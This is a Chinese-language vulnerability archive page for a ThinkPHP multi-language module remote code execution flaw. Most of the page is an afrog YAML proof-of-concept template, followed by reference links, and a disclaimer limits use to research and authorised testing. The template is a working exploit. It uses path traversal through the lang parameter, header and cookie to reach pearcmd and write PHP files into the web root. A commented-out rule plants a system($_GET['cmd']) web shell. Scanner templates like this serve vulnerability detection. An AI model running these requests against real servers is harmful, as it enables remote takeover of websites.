---
title: 'thinkphp-lang-rce: thinkphpRce'
cve: ''
severity: 高危
type: ''
vendor: ''
product: thinkphp
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/thinkphp-lang-rce.yaml
biupoc_url: https://poc.biu.life/ti/KSmnvjzRNFXwJu9E_FsyR7lfcEiOCcAsZ1KxsvgPc0RYJQo4tyj9SFiyfA2NUu37AA
references:
- https://github.com/Mr-xn/thinkphp_lang_RCE
- https://github.com/vulhub/vulhub/tree/master/thinkphp/lang-rce
- https://www.cnblogs.com/ZyonSec/p/19021582
- https://github.com/sukabuliet/ThinkphpRCE
- https://hub.docker.com/r/vulhub/thinkphp
- https://www.sentinelone.com/vulnerability-database/cve-2022-47945/
- https://github.com/AN5I/cve-2025-63888-exploit
---

# thinkphp-lang-rce: thinkphpRce

> 数据来源：[BiuPoC](https://poc.biu.life/ti/KSmnvjzRNFXwJu9E_FsyR7lfcEiOCcAsZ1KxsvgPc0RYJQo4tyj9SFiyfA2NUu37AA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：thinkphp
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

thinkphp多语言模块存在Rce漏洞app="Thinkphp"

## PoC

```yaml
id: thinkphp-lang-rce

info:
    name: thinkphpRce
    author: 7eleven
    severity: high
    description: |
        thinkphp多语言模块存在Rce漏洞
        app="Thinkphp"
set:
  n1: randomInt(800000000, 1000000000)
payloads:
    payloads:
      parm1: |
          "?lang=../../../../../../../../usr/local/lib/php/pearcmd&+config-create+/<?="
      parm2: |
          "?+config-create+/<?="
rules:
  # r00:
  #     request:
  #       method: GET
  #       path: "/public/?+config-create+/&&lang=../../../../../../../../usr/local/lib/php/pearcmd&/<?=system($_GET['cmd'])?>+/var/www/html/{{n1}}.php"
  #     expression: response.status == 200 && response.body.bcontains(b'CONFIGURATION')
  r0:
    request:
      method: GET
      path: "/{{parm1}}md5({{n1}});?>+/var/www/html/{{n1}}.php"
      headers: 
        think-lang: ../../../../../../../../usr/local/lib/php/pearcmd
        Cookie: think_lang=../../../../../../../../usr/local/lib/php/pearcmd
    expression: response.status == 200
  r1:
    request:
      method: GET
      path: "/{{parm2}}md5({{n1}});?>+/var/www/html/{{n1}}.php"
      headers: 
        think-lang: ../../../../../../../../usr/local/lib/php/pearcmd
        Cookie: think_lang=../../../../../../../../usr/local/lib/php/pearcmd
    expression: response.status == 200
  r2:
    request:
      method: GET
      path: ^{{n1}}.php
    expression: response.body.bcontains(bytes(md5(string(n1))))
expression: (r0() || r1()) && r2()
```

独立文件：[`pocs/2025/2025_thinkphp-lang-rce-thinkphprce.yaml`](../../pocs/2025/2025_thinkphp-lang-rce-thinkphprce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/thinkphp-lang-rce.yaml
- https://github.com/Mr-xn/thinkphp_lang_RCE
- https://github.com/vulhub/vulhub/tree/master/thinkphp/lang-rce
- https://www.cnblogs.com/ZyonSec/p/19021582
- https://github.com/sukabuliet/ThinkphpRCE
- https://hub.docker.com/r/vulhub/thinkphp
- https://www.sentinelone.com/vulnerability-database/cve-2022-47945/
- https://github.com/AN5I/cve-2025-63888-exploit
